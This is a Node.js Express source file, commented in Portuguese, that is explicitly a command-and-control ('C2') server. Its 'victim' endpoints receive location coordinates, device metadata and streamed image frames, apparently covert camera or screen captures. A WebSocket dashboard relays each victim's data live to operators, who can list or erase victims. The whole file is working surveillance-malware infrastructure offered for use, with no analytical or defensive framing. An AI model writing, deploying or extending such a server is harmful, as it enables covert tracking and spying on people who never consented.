const express = require('express');
const path = require('path');
const fs = require('fs-extra');
const http = require('http');
const { WebSocketServer, WebSocket } = require('ws');

const app = express();
const PORT = process.env.PORT || 3000;

// --- CONFIGURAÇÕES DE PASTA ---
// Usa __dirname para garantir o caminho absoluto correto
const DATA_DIR = path.join(__dirname, 'data');
const UPLOADS_DIR = path.join(DATA_DIR, 'uploads');
const CLIENTS_DIR = path.join(DATA_DIR, 'clients');

// Cria pastas se não existirem
[DATA_DIR, UPLOADS_DIR, CLIENTS_DIR].forEach(dir => {
    if (!fs.existsSync(dir)) {
        try {
            fs.mkdirSync(dir, { recursive: true });
            console.log(`✅ Pasta criada: ${dir}`);
        } catch (err) {
            console.error(`❌ Erro ao criar pasta ${dir}:`, err);
        }
    }
});

// --- MIDDLEWARES ---
app.use(express.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

// Rota Dedicada para o Dashboard do Admin
app.get('/admin', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'dashboard.html'));
});

// Log de rotas para debug
app.use((req, res, next) => {
    console.log(`[${new Date().toISOString()}] ${req.method} ${req.url}`);
    next();
});

// --- ESTADO EM MEMÓRIA ---
const activeClients = new Map();

// --- WEBSOCKET SERVER ---
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

wss.on('connection', (ws, req) => {
    const clientIp = req.socket.remoteAddress;
    console.log(`[WS] Operador conectado de: ${clientIp}`);
    
    // Enviar estado inicial aos operadores
    const initialState = {
        type: 'INIT',
        clients: Array.from(activeClients.values())
    };
    ws.send(JSON.stringify(initialState));

    ws.on('message', (data) => {
        try {
            const msg = JSON.parse(data);
            console.log(`[WS] Comando recebido: ${msg.type}`);
        } catch (e) {
            console.error('[WS] Mensagem inválida do operador:', e.message);
        }
    });

    ws.on('close', () => {
        console.log('[WS] Operador desconectado');
    });

    ws.on('error', (err) => {
        console.error('[WS] Erro no socket do operador:', err.message);
    });
});

// Função para notificar todos os operadores conectados
function broadcastToOperators(message) {
    const msg = JSON.stringify(message);
    wss.clients.forEach(client => {
        if (client.readyState === WebSocket.OPEN) {
            client.send(msg);
        }
    });
}

// --- ENDPOINTS DA VÍTIMA ---

// 1. Heartbeat/Telemetria
app.post('/api/telemetry', (req, res) => {
    try {
        const { id, coords, meta } = req.body;
        
        if (!id) {
            return res.status(400).json({ error: 'ID is required' });
        }

        const clientState = {
            id,
            lastSeen: Date.now(),
            coords,
            meta,
            isOnline: true
        };
        
        activeClients.set(id, clientState);
        
        // Salvar log simplificado (apenas metadados, não frames)
        const logFile = path.join(CLIENTS_DIR, `${id}.log.json`);
        let logs = [];
        if (fs.existsSync(logFile)) {
            try { 
                const content = fs.readFileSync(logFile, 'utf8');
                logs = JSON.parse(content);
            } catch (e) { 
                logs = []; // Arquivo corrompido, reinicia
            }
        }
        logs.push({ timestamp: new Date().toISOString(), coords, meta });
        
        // Manter apenas os últimos 100 logs para evitar estouro de disco
        if (logs.length > 100) logs.shift();
        
        try {
            fs.writeFileSync(logFile, JSON.stringify(logs, null, 2));
        } catch (e) {
            console.error(`Erro ao salvar log para ${id}:`, e.message);
        }

        // Notificar Dashboard
        broadcastToOperators({ 
            type: 'TELEMETRY', 
            clientId: id, 
            payload: clientState 
        });
        
        res.json({ status: 'ok' });
    } catch (err) {
        console.error('Erro em /api/telemetry:', err);
        res.status(500).json({ error: 'Internal Server Error' });
    }
});

// 2. Upload de Frames
app.post('/api/stream/:clientId', express.raw({ type: 'application/octet-stream', limit: '50mb' }), (req, res) => {
    try {
        const { clientId } = req.params;
        const { timestamp } = req.query;
        
        if (!req.body || req.body.length === 0) {
            return res.status(400).json({ error: 'No data received' });
        }
        
        const fileName = `frame_${clientId}_${timestamp}.jpg`;
        const filePath = path.join(UPLOADS_DIR, fileName);
        
        // Salvar arquivo
        fs.writeFileSync(filePath, req.body);

        // Limpeza simples: Manter apenas os últimos 20 frames por cliente
        const clientFrames = fs.readdirSync(UPLOADS_DIR)
            .filter(f => f.startsWith(`frame_${clientId}_`))
            .sort();
            
        if (clientFrames.length > 20) {
            // Apagar os mais antigos (primeiros da lista)
            clientFrames.slice(0, clientFrames.length - 20).forEach(oldFrame => {
                try {
                    fs.unlinkSync(path.join(UPLOADS_DIR, oldFrame));
                } catch (e) {
                    console.error('Erro ao apagar frame antigo:', e.message);
                }
            });
        }

        // Notificar Dashboard
        broadcastToOperators({ 
            type: 'NEW_FRAME', 
            clientId, 
            url: `/uploads/${fileName}`,
            timestamp: parseInt(timestamp)
        });

        res.json({ status: 'ok', size: req.body.length });
    } catch (err) {
        console.error('Erro em /api/stream:', err);
        res.status(500).json({ error: 'Failed to save frame' });
    }
});

// --- ENDPOINTS DO OPERADOR (DASHBOARD) ---

// Listar todos os clientes conhecidos
app.get('/api/clients', (req, res) => {
    res.json(Array.from(activeClients.values()));
});

// Limpar dados de um cliente
app.delete('/api/clients/:id', (req, res) => {
    const { id } = req.params;
    activeClients.delete(id);
    
    const logFile = path.join(CLIENTS_DIR, `${id}.log.json`);
    if (fs.existsSync(logFile)) {
        try {
            fs.removeSync(logFile);
        } catch (e) {
            console.error('Erro ao remover log:', e.message);
        }
    }
    
    res.json({ status: 'deleted' });
});

// --- TRATAMENTO DE ERROS GLOBAL ---
app.use((err, req, res, next) => {
    console.error('Erro não tratado no Express:', err.stack || err.message);
    res.status(500).json({ error: 'Internal Server Error', details: err.message });
});

// --- INICIALIZAÇÃO ---
server.listen(PORT, () => {
    console.log(`✅ C2 Server rodando na porta ${PORT}`);
    console.log(`📂 Pasta de dados: ${DATA_DIR}`);
    console.log(`📡 WebSocket ativo`);
    console.log(`🌐 Admin Dashboard disponível em: /admin`);
});

// --- PROTEÇÃO DO PROCESSO ---
// Prevenir crash por unhandled promise rejection
process.on('unhandledRejection', (reason, promise) => {
    console.error('Unhandled Rejection at:', promise, 'reason:', reason);
});

// Prevenir crash por erro não capturado
process.on('uncaughtException', (err) => {
    console.error('Uncaught Exception:', err.stack);
    // Em produção, você pode querer encerrar o processo aqui para o Render reiniciar
    // process.exit(1);
});
